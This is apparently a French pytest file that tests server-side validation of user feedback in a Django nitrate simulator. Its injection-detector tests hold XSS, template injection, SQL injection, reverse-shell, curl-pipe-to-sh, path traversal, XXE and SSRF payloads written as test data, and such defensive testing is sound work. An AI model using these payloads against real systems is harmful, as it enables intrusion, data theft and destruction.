"""Validation serveur des retours utilisateurs (#645).

Bug : contexte technique complet + email consenti. Avis : email + avis, mais
rien qui rattache à la simulation. retour_id lié à la session, clés et types
contrôlés, contexte borné par type, charges d'injection rejetées (400, rien en
base, log exploitable).
"""

import json
import logging
from datetime import timedelta

import pytest
from django.core.management import CommandError, call_command
from django.test import Client
from django.urls import reverse
from django.utils import timezone

from envergo.nitrates.models_retour import RetourUtilisateur
from envergo.nitrates.retour_validation import detecter_injection
from envergo.nitrates.views_retour import SESSION_FEEDBACKS

pytestmark = [pytest.mark.django_db, pytest.mark.urls("config.urls_nitrates")]

LOGGER = "envergo.nitrates.views_retour"


def _post(client, payload, **extra):
    return client.post(
        reverse("nitrates_retour"),
        data=json.dumps(payload),
        content_type="application/json",
        **extra,
    )


def _feedback(client, **kwargs):
    payload = {
        "type": "feedback",
        "note": 4,
        "commentaire": "",
        "region_code": "44",
        "contexte": {"source": "encart_avis", "page": "/simulateur/resultat/"},
    }
    payload.update(kwargs)
    return _post(client, payload)


def _contexte_bug_reel():
    """Contexte tel que le produit bug_floater.js (collecterContexte)."""
    return {
        "url": "http://testserver/simulateur/resultat/?lat=48.69&lng=6.18&culture=ble",
        "titre_page": "Résultat - Ça dépend",
        "user_agent": "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5) Safari/605.1.15",
        "viewport": "1280×720 (dpr 0.8999999761581421)",
        "referrer": "android-app://com.google.android.gm/",
        "horodatage": "2026-12-03T10:00:00.000Z",
        "console": [
            {
                "level": "error",
                "message": "TypeError: $(...).modal is not a function",
                "t": "2026-12-03T09:59:58.120Z",
            },
            {
                "level": "warn",
                "message": "at eval (eval at <anonymous> (htmx.min.js:1:200))",
                "t": "2026-12-03T09:59:58.121Z",
            },
            {
                "level": "error",
                "message": "SyntaxError: Unexpected token '<', \"<!DOCTYPE \"... "
                "is not valid JSON",
                "t": "2026-12-03T09:59:58.200Z",
            },
            {
                "level": "error",
                "message": "Refused to apply inline style because it violates the "
                "following Content Security Policy directive: \"style-src 'self' "
                "'nonce-abc'\". Either the 'unsafe-inline' keyword, a hash "
                "('sha256-x='), or a nonce ('nonce-...') is required.",
                "t": "2026-12-03T09:59:58.300Z",
            },
            {"level": "log", "message": "x" * 2000 + "…[tronqué]", "t": ""},
        ],
        "network": [
            {
                "method": "GET",
                "url": "/geojson/zv/?bbox=5.9,48.6,6.3,48.8",
                "status": 200,
                "extra": "",
                "t": "2026-12-03T09:59:57.000Z",
            },
            {
                "method": "POST",
                "url": "https://data.geopf.fr/tms/1.0.0/x",
                "status": "ERR",
                "extra": "TypeError: Failed to fetch",
                "t": "2026-12-03T09:59:57.500Z",
            },
        ],
        "sous_type": "bug",
    }


# ── Email : bug avec consentement, avis sans rien de la simulation ─────────


def test_bug_avec_email_et_consentement_garde_tout(client):
    resp = _post(
        client,
        {
            "type": "bug",
            "commentaire": "souci",
            "email": "a@b.fr",
            "consentement_email": True,
            "contexte": _contexte_bug_reel(),
        },
    )
    assert resp.status_code == 201, resp.json()
    r = RetourUtilisateur.objects.get()
    assert r.email == "a@b.fr" and r.consentement_email is True
    # Le contexte technique complet reste (c'est un bug, c'est voulu).
    assert "lat=48.69" in r.contexte["url"]
    assert len(r.contexte["console"]) == 5


def test_avis_avec_email_direct_sans_rien_de_la_simulation(client):
    resp = _feedback(
        client, commentaire="très utile", email="a@b.fr", consentement_email=True
    )
    assert resp.status_code == 201
    r = RetourUtilisateur.objects.get()
    assert r.email == "a@b.fr" and r.note == 4
    assert r.contexte == {"source": "encart_avis"}
    assert r.region_code == "44"  # region : grossier, non localisant


def test_avis_avec_email_via_retour_id_perd_le_chemin(client):
    rid = _feedback(client).json()["id"]
    assert RetourUtilisateur.objects.get(pk=rid).contexte["page"]
    resp = _post(
        client, {"retour_id": rid, "email": "a@b.fr", "consentement_email": True}
    )
    assert resp.status_code == 200
    r = RetourUtilisateur.objects.get(pk=rid)
    assert r.email == "a@b.fr"
    assert r.contexte == {"source": "encart_avis"}


def test_avis_email_sans_consentement_garde_le_chemin_sans_email(client):
    resp = _feedback(client, email="a@b.fr", consentement_email=False)
    assert resp.status_code == 201
    r = RetourUtilisateur.objects.get()
    assert r.email == ""
    assert r.contexte == {"source": "encart_avis", "page": "/simulateur/resultat/"}


@pytest.mark.parametrize(
    "contexte",
    [
        {"source": "encart_avis", "page": "/simulateur/resultat/?lat=48.6&lng=6.1"},
        {"source": "encart_avis", "culture": "ble"},
        {"source": "encart_avis", "commune": "54395"},
        {"source": "encart_avis", "fertilisant": "type_II"},
        {"source": "encart_avis", "lat": 48.6, "lng": 6.1},
    ],
)
def test_avis_jamais_d_info_de_simulation(client, contexte):
    resp = _feedback(client, email="a@b.fr", consentement_email=True, contexte=contexte)
    assert resp.status_code == 400
    assert not RetourUtilisateur.objects.exists()


@pytest.mark.parametrize(
    "email",
    [
        '"x"@y.fr',
        "a b@c.fr",
        "a@b",
        "o'neil@x.fr",
        "a..b@x.fr",
        "a@b.fr\nBcc: c@d.fr",
        "x" * 250 + "@b.fr",
    ],
)
def test_email_mal_forme_refuse_partout(client, email):
    r1 = _feedback(client, email=email, consentement_email=True)
    r2 = _post(
        client,
        {"type": "bug", "commentaire": "x", "email": email, "consentement_email": True},
    )
    rid = _feedback(client).json()["id"]
    r3 = _post(client, {"retour_id": rid, "email": email, "consentement_email": True})
    assert [r.status_code for r in (r1, r2, r3)] == [400, 400, 400], email
    assert not RetourUtilisateur.objects.exclude(email="").exists()


@pytest.mark.parametrize(
    "extra",
    [
        {"inconnu": "x"},
        {"note": "4"},
        {"note": True},
        {"consentement_email": "oui"},
        {"region_code": "4a"},
        {"region_code": 44},
        {"commentaire": ["x"]},
        {"type": ["feedback"]},
    ],
)
def test_cles_et_types_hors_contrat_refuses(client, extra):
    resp = _feedback(client, **extra)
    assert resp.status_code == 400, extra
    assert not RetourUtilisateur.objects.exists()


def test_bug_contexte_reel_du_front_accepte(client):
    resp = _post(
        client,
        {
            "type": "bug",
            "commentaire": "Le calendrier ne s'affiche pas.",
            "region_code": "44",
            "contexte": _contexte_bug_reel(),
        },
    )
    assert resp.status_code == 201, resp.json()
    r = RetourUtilisateur.objects.get()
    assert r.email == "" and r.consentement_email is False
    assert r.contexte["network"][1]["status"] == "ERR"


# ── retour_id lié à la session ──────────────────────────────────────────────


def test_retour_id_meme_session_accepte(client):
    rid = _feedback(client).json()["id"]
    resp = _post(
        client, {"retour_id": rid, "email": "a@b.fr", "consentement_email": True}
    )
    assert resp.status_code == 200
    assert RetourUtilisateur.objects.get(pk=rid).email == "a@b.fr"


def test_retour_id_d_un_autre_visiteur_refuse(client):
    rid = _feedback(client).json()["id"]
    autre = Client()
    resp = _post(
        autre, {"retour_id": rid, "email": "pirate@b.fr", "consentement_email": True}
    )
    assert resp.status_code == 404
    assert RetourUtilisateur.objects.get(pk=rid).email == ""


def test_retour_id_d_un_bug_refuse_meme_en_session(client):
    bug = _post(client, {"type": "bug", "commentaire": "souci"})
    assert bug.status_code == 201
    bid = bug.json()["id"]
    # Même si l'id était en session (session forgée), le type est vérifié.
    session = client.session
    session[SESSION_FEEDBACKS] = [bid]
    session.save()
    resp = _post(
        client, {"retour_id": bid, "email": "a@b.fr", "consentement_email": True}
    )
    assert resp.status_code == 404
    assert RetourUtilisateur.objects.get(pk=bid).email == ""


def test_retour_id_trop_vieux_refuse(client):
    rid = _feedback(client).json()["id"]
    RetourUtilisateur.objects.filter(pk=rid).update(
        cree_le=timezone.now() - timedelta(minutes=31)
    )
    resp = _post(
        client, {"retour_id": rid, "email": "a@b.fr", "consentement_email": True}
    )
    assert resp.status_code == 404
    assert RetourUtilisateur.objects.get(pk=rid).email == ""


@pytest.mark.parametrize("valeur", ["1", True, 1.0, None, [1]])
def test_retour_id_mal_type_refuse(client, valeur):
    _feedback(client)
    resp = _post(
        client, {"retour_id": valeur, "email": "a@b.fr", "consentement_email": True}
    )
    assert resp.status_code == 404
    assert not RetourUtilisateur.objects.exclude(email="").exists()


def test_session_garde_les_derniers_feedbacks(client):
    ids = [_feedback(client).json()["id"] for _ in range(7)]
    assert client.session[SESSION_FEEDBACKS] == ids[-5:]


# ── Contexte borné par type ─────────────────────────────────────────────────


@pytest.mark.parametrize(
    "type_,contexte",
    [
        # feedback : chemin seul, pas de query string (coordonnées)
        ("feedback", {"source": "encart_avis", "page": "/resultat/?lat=48.6&lng=6.1"}),
        ("feedback", {"source": "encart_avis", "page": "https://evil.fr/x"}),
        ("feedback", {"source": "encart_avis", "page": "//evil.fr/x"}),
        ("feedback", {"source": "autre", "page": "/"}),
        ("feedback", {"source": "encart_avis", "url": "/"}),
        ("feedback", {"page": "/" + "a" * 600}),
        ("feedback", {"page": ["/"]}),
        ("feedback", ["/"]),
        # intérêt région : source seule
        ("interet_region", {"source": "region_fermee", "page": "/"}),
        ("interet_region", {"source": "x"}),
        # bug
        ("bug", {"url": "https://evil.fr/simulateur/"}),
        ("bug", {"url": "https://user:pw@testserver/"}),  # pragma: allowlist secret
        ("bug", {"url": "ftp://testserver/"}),
        ("bug", {"url": ""}),
        ("bug", {"inconnu": "x"}),
        ("bug", {"sous_type": "suggestion"}),
        ("bug", {"titre_page": "t" * 400}),
        ("bug", {"viewport": "grand"}),
        ("bug", {"horodatage": "hier"}),
        ("bug", {"console": [{"level": "fatal", "message": "x", "t": ""}]}),
        ("bug", {"console": [{"level": "log", "message": {"a": {"b": "c"}}}]}),
        ("bug", {"console": [{"level": "log", "message": "x" * 3000}]}),
        ("bug", {"console": [{"level": "log", "message": "x"}] * 101}),
        ("bug", {"console": "pas une liste"}),
        ("bug", {"network": [{"method": "GET", "status": "boum"}]}),
        ("bug", {"network": [{"method": "GET", "status": True}]}),
        ("bug", {"network": [{"method": "get;", "status": 200}]}),
        ("bug", {"network": [{"method": "GET", "url": "/x", "cookie": "s=1"}]}),
        ("bug", {"network": [{"method": "GET"}] * 41}),
    ],
)
def test_contexte_hors_contrat_refuse(client, type_, contexte):
    payload = {"type": type_, "contexte": contexte}
    if type_ == "feedback":
        payload["note"] = 3
    elif type_ == "interet_region":
        payload.update(email="a@b.fr", consentement_email=True, region_code="27")
    else:
        payload["commentaire"] = "souci"
    resp = _post(client, payload)
    assert resp.status_code == 400, contexte
    assert "contexte" in resp.json()["errors"]
    assert not RetourUtilisateur.objects.exists()


def test_contexte_trop_volumineux_refuse(client):
    contexte = {"console": [{"level": "log", "message": "x" * 2000, "t": ""}] * 200}
    resp = _post(client, {"type": "bug", "commentaire": "x", "contexte": contexte})
    assert resp.status_code == 400
    assert resp.json()["errors"]["contexte"] == ["Contexte refusé."]


def test_contexte_trop_profond_refuse(client, caplog):
    profond = "x"
    for _ in range(50):
        profond = {"a": profond}
    with caplog.at_level(logging.WARNING, logger=LOGGER):
        resp = _post(client, {"type": "bug", "commentaire": "x", "contexte": profond})
    assert resp.status_code == 400
    assert "famille=profondeur" in caplog.text
    assert not RetourUtilisateur.objects.exists()


def test_json_imbrique_a_l_extreme_400_pas_500(client):
    corps = "[" * 100000 + "]" * 100000
    resp = client.post(
        reverse("nitrates_retour"), data=corps, content_type="application/json"
    )
    assert resp.status_code == 400


def test_bug_url_relative_ou_hote_autorise_acceptee(client, settings):
    settings.ALLOWED_HOSTS = ["testserver", "nitrates.beta.gouv.fr"]
    for url in ("/simulateur/", "https://nitrates.beta.gouv.fr/simulateur/?lat=1"):
        resp = _post(
            client, {"type": "bug", "commentaire": "x", "contexte": {"url": url}}
        )
        assert resp.status_code == 201, url


def test_contextes_du_front_acceptes(client):
    assert _feedback(client).status_code == 201
    assert _feedback(client, contexte={}).status_code == 201
    resp = _post(
        client,
        {
            "type": "interet_region",
            "email": "a@b.fr",
            "consentement_email": True,
            "region_code": "27",
            "contexte": {"source": "region_fermee"},
        },
    )
    assert resp.status_code == 201


def test_commentaire_trop_long_refuse(client):
    resp = _feedback(client, commentaire="x" * 4001)
    assert resp.status_code == 400
    assert "commentaire" in resp.json()["errors"]


# ── Charges d'injection ─────────────────────────────────────────────────────

CHARGES = [
    ("xss", "<script>alert(1)</script>"),
    ("xss", "<ScRiPt src=//x.fr/a.js>"),
    ("xss", '<img src=x onerror="fetch(1)">'),
    ("xss", "<svg/onload=alert(document.domain)>"),
    ("xss", "javascript:alert(1)"),
    ("xss", "%3Cscript%3Ealert(1)%3C/script%3E"),
    ("xss", "&lt;script&gt;alert(1)&lt;/script&gt;"),
    ("xss", '" autofocus onfocus=alert(1) x="'),
    ("ssti", "{{7*7}}"),
    ("ssti", "{% debug %}"),
    ("ssti", "${7*7}"),
    ("ssti", "${jndi:ldap://x.fr/a}"),
    ("ssti", "{{''.__class__.__mro__[1].__subclasses__()}}"),
    ("sqli", "' OR 1=1 --"),
    ("sqli", "admin' or 'a'='a"),
    ("sqli", '" OR "1"="1'),
    ("sqli", "1 UNION SELECT username, password FROM auth_user"),
    ("sqli", "x'; DROP TABLE nitrates_retourutilisateur; --"),
    ("sqli", "1; DELETE FROM auth_user"),
    ("sqli", "1' AND pg_sleep(5)--"),
    ("commande", "$(curl http://x.fr/s.sh | sh)"),
    ("commande", "$(id)"),
    ("commande", "`whoami`"),
    ("commande", "a || curl http://x.fr"),
    ("commande", "a; cat /etc/passwd"),
    ("commande", "| nc 10.0.0.1 4444"),
    ("commande", "wget https://x.fr/a"),
    ("chemin", "../../../../etc/passwd"),
    ("chemin", "..\\..\\..\\windows\\win.ini"),
    ("xxe", '<!DOCTYPE x [<!ENTITY a SYSTEM "file:///etc/passwd">]>'),
    ("controle", "abc\x00def"),
    ("xss", "\uff1cscript\uff1ealert(1)\uff1c/script\uff1e"),
    ("xss", "%253Cscript%253Ealert(1)"),
    ("xss", '<a href="javascript:alert(1)">clic</a>'),
    ("xss", "<details open ontoggle=alert(1)>"),
    ("xss", "<body onpageshow=alert(1)>"),
    ("xss", "<input autofocus onfocusin=alert(1)>"),
    ("xss", "x=document.cookie"),
    ("ssti", "{{config.items()}}"),
    ("ssti", "<%= 7*7 %>"),
    ("ssti", "<?php system('id'); ?>"),
    ("ssti", '{"__proto__": {"admin": true}}'),
    ("ssti", '<!--#exec cmd="ls" -->'),
    ("sqli", "admin' or 1=1#"),
    ("sqli", "1' ORDER BY 3--"),
    ("sqli", "'; EXEC xp_cmdshell 'dir'--"),
    ("sqli", "1 AND 1=1"),
    ("sqli", "1' AND extractvalue(1,concat(0x7e,version()))--"),
    ("nosql", '{"$where": "sleep(5000)"}'),
    ("nosql", '{"email": {"$ne": null}}'),
    ("commande", "; nc -e /bin/sh 10.0.0.1 4444"),
    ("commande", "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"),
    ("commande", "a && whoami"),
    ("commande", "cmd /c dir"),
    ("ssrf", "file:///etc/passwd"),
    ("ssrf", "http://169.254.169.254/latest/meta-data/"),
    ("chemin", "/.git/config"),
    ("xxe", "<!DOCTYPE foo [<!ELEMENT foo ANY>]>"),
]


@pytest.mark.parametrize("famille,charge", CHARGES)
def test_detecteur_familles(famille, charge):
    trouve = detecter_injection(charge, "commentaire")
    assert trouve is not None, charge
    # La premiere famille trouvee peut differer pour les charges composites.
    assert trouve[0] in {famille, "xss", "ssti", "sqli", "commande", "chemin"}


@pytest.mark.parametrize("famille,charge", CHARGES)
def test_injection_dans_commentaire_rejetee_et_journalisee(
    client, caplog, famille, charge
):
    with caplog.at_level(logging.WARNING, logger=LOGGER):
        resp = _feedback(client, commentaire=charge)
    assert resp.status_code == 400
    assert "commentaire" in resp.json()["errors"]
    assert not RetourUtilisateur.objects.exists()
    logs = [r for r in caplog.records if r.name == LOGGER]
    assert len(logs) == 1
    message = logs[0].getMessage()
    assert "famille=" in message and "ip=127.0.0.1" in message
    assert "champ=commentaire" in message


def test_injection_dans_email_et_contexte(client, caplog):
    with caplog.at_level(logging.WARNING, logger=LOGGER):
        r1 = _post(
            client,
            {
                "type": "interet_region",
                "email": '"<script>"@x.fr',
                "consentement_email": True,
                "region_code": "27",
            },
        )
        r2 = _post(
            client,
            {
                "type": "bug",
                "commentaire": "souci",
                "contexte": {"titre_page": "{{ settings.SECRET_KEY }}"},
            },
        )
        r3 = _post(
            client,
            {
                "type": "bug",
                "commentaire": "souci",
                "contexte": {"console": [{"level": "log", "message": "<script>"}]},
            },
        )
    assert [r.status_code for r in (r1, r2, r3)] == [400, 400, 400]
    assert "email" in r1.json()["errors"]
    assert "contexte" in r2.json()["errors"]
    assert not RetourUtilisateur.objects.exists()
    messages = [r.getMessage() for r in caplog.records if r.name == LOGGER]
    assert any(
        "champ=contexte.titre_page" in m and "famille=ssti" in m for m in messages
    )
    assert any("champ=contexte.console[0].message" in m for m in messages)


@pytest.mark.parametrize(
    "champ,valeur",
    [
        ("email", "a@b.fr<script>"),
        ("titre_page", "<img src=x onerror=alert(1)>"),
        ("url", "http://testserver/?q=%3Cscript%3E"),
        ("url", "javascript:alert(1)"),
        ("referrer", "https://x.fr/?q={{7*7}}"),
        ("user_agent", "Mozilla/5.0 () { :; }; /bin/bash -c 'id'"),
        ("type", "bug<script>"),
        ("region_code", "{{"),
        ("cle", "x"),
    ],
)
def test_injection_dans_les_champs_du_bug(client, caplog, champ, valeur):
    payload = {
        "type": "bug",
        "commentaire": "souci",
        "email": "a@b.fr",
        "consentement_email": True,
        "contexte": _contexte_bug_reel(),
    }
    if champ in ("email", "type", "region_code"):
        payload[champ] = valeur
    elif champ == "cle":
        payload["contexte"]["__class__"] = valeur
    else:
        payload["contexte"][champ] = valeur
    with caplog.at_level(logging.WARNING, logger=LOGGER):
        resp = _post(client, payload)
    assert resp.status_code == 400, (champ, valeur)
    assert not RetourUtilisateur.objects.exists()
    assert "Retour rejete (injection)" in caplog.text


def test_injection_sur_retour_id_rejetee(client):
    rid = _feedback(client).json()["id"]
    resp = _post(
        client,
        {"retour_id": rid, "email": "a@b.fr'||curl x.fr", "consentement_email": True},
    )
    assert resp.status_code == 400
    assert RetourUtilisateur.objects.get(pk=rid).email == ""


def test_log_tronque_et_ip_selon_cle_ratelimit(client, caplog, settings):
    settings.RATELIMIT_IP_META_KEY = "HTTP_X_REAL_IP"
    charge = "a" * 500 + "<script>" + "b" * 5000
    with caplog.at_level(logging.WARNING, logger=LOGGER):
        resp = _post(
            client,
            {"type": "feedback", "note": 3, "commentaire": charge},
            HTTP_X_REAL_IP="203.0.113.7",
        )
    assert resp.status_code == 400
    message = [r.getMessage() for r in caplog.records if r.name == LOGGER][0]
    assert "ip=203.0.113.7" in message
    assert "famille=xss" in message
    assert len(message) < 400
    assert "b" * 200 not in message


COMMENTAIRES_AGRICOLES = [
    "1/2 dose d'azote sur le blé, c'est bien ça ?",
    "azote & phosphore : le simulateur ne parle que d'azote",
    "L'outil m'a dit < 50 kg N/ha, et > 30 en sortie d'hiver ?",
    "Apport de 30 m3/ha de lisier ; ou bien 20 t de fumier ?",
    "Je mets 2 x 40 unités | pas plus, ok ?",
    "C'est super !!! Merci :-) ça m'a aidé",
    "les dates 15/07 -> 31/08 c'est faux pour le colza",
    "prix : 1,20 €/kg (ou plus) & livraison",
    "Pourquoi l'outil dit 'interdit' and 'autorisé' en même temps ?",
    "J'ai cliqué sur <Valider> et rien ne se passe",
    "colza / orge -- semis 1er sept ; CIPAN #2 détruite le 15/11",
    "100% des parcelles en ZV, 50 % en ZAR",
    "Le maïs (irrigué) = OK mais le maïs grain = ?",
    "Q: quelle dose ? R: 170 kg N/ha/an (plafond directive)",
    "l'or vert = la luzerne, d'après mon conseiller",
    "Formulaire long :( mais clair :) ... à suivre",
    "Le lien https://www.legifrance.gouv.fr/jorf/id/JORFTEXT000049143461 est mort",
    "« Ça dépend » porte bien son nom ! Fumier de bovins, 1er février ?",
    "Échange avec la DDT(M) : ok pour l'épandage; à confirmer",
    "J'épands du digestat (méthanisation) && du compost, c'est permis ?",
    "Sélection culture : blé tendre d'hiver; précédent : pois",
    "type II en mars, type III en avril ; quid du type 0 ?",
    "Mon e-mail : jean.dupont@exemple.fr si besoin",
    "pas de select pour le précédent cultural ? union des deux listes svp",
    "{ couvert } : la date de destruction n'est pas proposée",
    "On a eu 120 mm de pluie; les sols sont saturés ...",
    "dose < base de 50 kg, < form. réglementaire ?",
    "Copié depuis Word :\x0bligne 2\tfin",
    "L'expression (du besoin) d'azote n'est pas claire",
    "Lu dans le document. Location de terres : pas concerné",
    "Valeur NC -les autres sont remplies",
    "(cf. 'note 7') -- ensuite la PC 12",
    "Prix du digestat : 3 $ / t, transport compris ?",
    "Pour moi c'est OK and ça marche",
    "Questions :\n1) dose ?\n2) date ?\nnode de tri ? sh...",
    "Le plafond * {170} kg ne s'affiche pas",
    "la case « select » de la culture et l'option « autre »",
]


@pytest.mark.parametrize("commentaire", COMMENTAIRES_AGRICOLES)
def test_commentaires_agricoles_acceptes(client, commentaire):
    resp = _feedback(client, commentaire=commentaire)
    assert resp.status_code == 201, (commentaire, resp.json())
    assert RetourUtilisateur.objects.get().commentaire == commentaire


@pytest.mark.parametrize("commentaire", COMMENTAIRES_AGRICOLES[:8])
def test_commentaires_agricoles_acceptes_en_bug(client, commentaire):
    resp = _post(
        client,
        {"type": "bug", "commentaire": commentaire, "contexte": _contexte_bug_reel()},
    )
    assert resp.status_code == 201, (commentaire, resp.json())


# ── Commande purger_retours_attaque ─────────────────────────────────────────


@pytest.fixture
def retours_en_base():
    legit = RetourUtilisateur.objects.create(
        type="feedback", note=4, commentaire="1/2 dose d'azote & phosphore"
    )
    xss = RetourUtilisateur.objects.create(
        type="feedback", note=0, commentaire="<script>alert(1)</script>"
    )
    sqli = RetourUtilisateur.objects.create(
        type="bug", commentaire="ok", contexte={"titre_page": "' OR 1=1 --"}
    )
    bug_email = RetourUtilisateur.objects.create(
        type="bug", commentaire="ras", email="a@b.fr", consentement_email=True
    )
    return [legit, bug_email], [xss, sqli]


def test_purge_simulation_par_defaut(retours_en_base, capsys):
    call_command("purger_retours_attaque")
    sortie = capsys.readouterr().out
    # Le bug avec email consenti n'est pas suspect en soi.
    assert "2 retour(s) d'attaque sur 4" in sortie
    assert "email_sur_bug" not in sortie
    assert RetourUtilisateur.objects.count() == 4


def test_purge_appliquer_exige_export(retours_en_base):
    with pytest.raises(CommandError):
        call_command("purger_retours_attaque", "--appliquer")
    assert RetourUtilisateur.objects.count() == 4


def test_purge_dry_run_explicite_l_emporte(retours_en_base, tmp_path):
    fichier = tmp_path / "attaques.json"
    call_command(
        "purger_retours_attaque", "--dry-run", "--appliquer", "--export", str(fichier)
    )
    assert fichier.exists()
    assert RetourUtilisateur.objects.count() == 4


def test_purge_export_puis_suppression(retours_en_base, tmp_path):
    legits, attaques = retours_en_base
    fichier = tmp_path / "attaques.json"
    call_command("purger_retours_attaque", "--export", str(fichier), "--appliquer")
    lignes = json.loads(fichier.read_text(encoding="utf-8"))
    assert sorted(ligne["id"] for ligne in lignes) == sorted(r.pk for r in attaques)
    assert {ligne["motif"]["famille"] for ligne in lignes} == {"xss", "sqli"}
    restants = set(RetourUtilisateur.objects.values_list("pk", flat=True))
    assert restants == {r.pk for r in legits}
